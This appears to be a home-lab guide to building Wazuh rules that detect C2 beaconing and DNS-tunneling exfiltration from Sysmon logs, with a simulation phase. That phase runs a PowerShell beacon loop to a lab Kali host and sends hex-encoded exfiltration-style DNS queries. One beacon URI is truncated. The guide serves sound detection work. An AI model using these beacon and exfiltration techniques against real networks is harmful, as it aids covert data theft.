# Guide 09: C2 Beaconing, DNS Telemetry & Network Threat Hunting

**Date:** December 21, 2026  
**Attacker & SIEM Host:** Kali Linux (`192.168.56.101`)  
**Target Domain Controller:** `Win-DC01` / `DC-COMPANY` (`Company.local` – `192.168.56.10`)  
**MITRE ATT&CK Coverage:** `T1071.001` (Web Protocols / HTTP C2 Beaconing), `T1071.004` (DNS Tunneling & Exfiltration), `T1048.003` (Exfiltration Over Unencrypted Non-C2 Protocol), `T1105` (Ingress Tool Transfer)

---

## 🎯 Objective

Expand endpoint telemetry beyond process creation and file changes to **network-layer threat detection**. We verify Sysmon network connection (`Event ID 3`) and DNS query (`Event ID 22`) logging on `Win-DC01`, engineer custom Wazuh detection rules (`Rules 100206`–`100207`) to catch outbound C2 beaconing from scripting engines (`powershell.exe`, `powershell_ise.exe`) and anomalous DNS exfiltration queries, and validate both detections in Wazuh Threat Hunting.

---

## 🛠️ Phase 1: Engineer Network & DNS Detection Rules (`Kali`)

By default, Sysmon logs network connections (`sysmon_event3`) and DNS queries (`sysmon_event_22`) as low-severity informational events. Adding targeted rules flags outbound connections initiated by living-off-the-land scripting binaries (`powershell.exe`, `powershell_ise.exe`, `cmd.exe`) and abnormally long subdomain queries used in DNS tunneling.

1. **Verify Sysmon Network (`Event ID 3`) & DNS (`Event ID 22`) Logging on `Win-DC01` (PowerShell as Administrator):**
   ```powershell
   sysmon64.exe -c | Select-String "NetworkConnect|DnsQuery"
   ```

2. **Append `Rule 100206` and `Rule 100207` to `/var/ossec/etc/rules/local_rules.xml` on Kali:**
   *(Note: In Wazuh's default Sysmon ruleset `0595-win-sysmon_rules.xml`, Event ID 3 maps to parent SID `61605` and Event ID 22 maps to parent SID `61650`.)*
   ```bash
   sudo tee -a /var/ossec/etc/rules/local_rules.xml << 'EOF'

   <group name="active_directory,c2_network,">
     <!-- Detect Outbound Network Connections Initiated by PowerShell or CMD (Sysmon Event ID 3) -->
     <rule id="100206" level="10">
       <if_sid>61605</if_sid>
       <field name="win.eventdata.initiated">^true$</field>
       <field name="win.eventdata.image" type="pcre2">(?i)\\(powershell|powershell_ise|pwsh|cmd|mshta|rundll32)\.exe$</field>
       <field name="win.eventdata.destinationIp" negate="yes">^127\.|^::1$</field>
       <mitre>
         <id>T1071.001</id>
         <id>T1105</id>
       </mitre>
       <description>Command &amp; Control: Outbound Network Connection Initiated by $(win.eventdata.image) to $(win.eventdata.destinationIp):$(win.eventdata.destinationPort)</description>
     </rule>

     <!-- Detect High-Entropy / Long Subdomain DNS Queries (Potential DNS Tunneling - Sysmon Event ID 22) -->
     <rule id="100207" level="11">
       <if_sid>61650</if_sid>
       <field name="win.eventdata.queryName" type="pcre2">[a-zA-Z0-9\-]{28,}\.</field>
       <mitre>
         <id>T1071.004</id>
         <id>T1048.003</id>
       </mitre>
       <description>Exfiltration / C2: Suspicious Long Subdomain DNS Query ($(win.eventdata.queryName)) by $(win.eventdata.image)</description>
     </rule>
   </group>
   EOF
   ```

3. **Validate XML syntax and restart `wazuh-manager`:**
   ```bash
   sudo /var/ossec/bin/wazuh-analysisd -t
   sudo systemctl restart wazuh-manager
   ```

---

## 📡 Phase 2: Simulate HTTP C2 Beaconing & DNS Exfiltration

1. **Start a Lightweight HTTP C2 Listener on Kali Linux (`192.168.56.101`):**
   ```bash
   python3 -m http.server 8443
   ```

2. **Simulate Periodic C2 Check-Ins & Encoded DNS Exfiltration from `Win-DC01` (PowerShell as Administrator):**
   * Run a 4-iteration PowerShell beacon loop checking into `192.168.56.101:8443` every 3 seconds, create a temporary wildcard DNS record so `*.exfil.company.local` resolves cleanly through the Windows DNS Client service (`Dnscache`), and send simulated hex-encoded DNS queries mimicking data exfiltration over DNS:
   ```powershell
   # 1. Simulate HTTP C2 Beaconing to Kali on port 8443 (triggers Rule 100206)
   1..4 | ForEach-Object {
     Invoke-WebRequest -Uri "http://192.168.56" -UseBasicParsing -ErrorAction SilentlyContinue | Out-Null
     Start-Sleep -Seconds 3
   }

   # 2. Add a temporary wildcard DNS record so *.exfil.company.local resolves via Dnscache
   Add-DnsServerResourceRecordA -Name "*.exfil" -ZoneName "Company.local" -IPv4Address "192.168.56.101" -ErrorAction SilentlyContinue

   # 3. Simulate DNS Exfiltration via long encoded subdomains (triggers Rule 100207)
   $chunks = @(
     "44432d434f4d50414e592d646f6d61696e2d61646d696e2d68617368.exfil.company.local",
     "7376635f73716c2d6b65726265726f732d7467732d7061796c6f6164.exfil.company.local"
   )
   foreach ($query in $chunks) {
     ping -n 1 $query | Out-Null
   }
   ```

 <img width="1499" height="444" alt="image" src="https://github.com/user-attachments/assets/a1752926-c2ff-4e2d-8636-5fce3da9815c" />
 

---

## 🔍 Phase 3: Network & DNS Telemetry Validation in Wazuh

1. **Inspect C2 Beaconing & DNS Exfiltration Alerts in Threat Hunting:**
   * Navigate to **Explore > Threat Hunting** (`Win-DC01` → **Events** tab) and filter for:
     ```text
     rule.id:(100206 OR 100207)
     ```
   * Expand one **`Rule 100206`** alert and one **`Rule 100207`** alert to verify the enriched endpoint fields:
     * **`Rule 100206` (`Sysmon Event ID 3`):** Shows `win.eventdata.image` (`powershell.exe` / `powershell_ise.exe`), `win.eventdata.destinationIp` (`192.168.56.101`), and `win.eventdata.destinationPort` (`8443`).
     * **`Rule 100207` (`Sysmon Event ID 22`):** Shows the full hex-encoded `win.eventdata.queryName` subdomain string and initiating process.

   

2. **Clean Up Lab Artifacts:**
   * Press **`Ctrl + C`** in the Kali terminal running `python3 -m http.server 8443`.
   * Remove the temporary wildcard DNS record on `Win-DC01`:
     ```powershell
     Remove-DnsServerResourceRecord -ZoneName "Company.local" -Name "*.exfil" -RRType A -Force
     ```
<img width="1704" height="1108" alt="Screenshot 2026-12-21 204653" src="https://github.com/user-attachments/assets/f37eae6a-af75-43f4-ad83-fc1dba6df7b7" />

---

## 📝 Key Lessons Learned

1. **Process-to-Network Attribution (`Sysmon Event ID 3`):** Firewall logs alone only show IP-to-IP traffic; Sysmon Event ID 3 binds every outbound socket directly to the exact initiating executable (`powershell.exe` / `powershell_ise.exe`), immediately exposing script-driven C2 beacons.
2. **Windows DNS Client ETW Behavior (`Sysmon Event ID 22`):** Sysmon hooks the Windows `Dnscache` service rather than raw UDP port 53 packets—queries that bypass `Dnscache` (such as `Resolve-DnsName -Server`) do not generate Event ID 22, whereas standard Windows API calls (`ping.exe`, `curl.exe`) are captured reliably once resolved.
3. **Tuning Legitimate AD DNS Noise:** Alerting on subdomain labels exceeding 28 characters catches encoded tunneling payloads, though production rules should exclude legitimate Active Directory GUID/SRV records (such as `_ldap._tcp.<guid>._msdcs.Company.local`) to prevent false positives during Domain Controller startups.
4. **Complete Endpoint Visibility:** Combining process (`Event ID 1`), file (`Event ID 11`), network (`Event ID 3`), and DNS (`Event ID 22`) rules creates layered coverage across the entire MITRE ATT&CK kill chain.
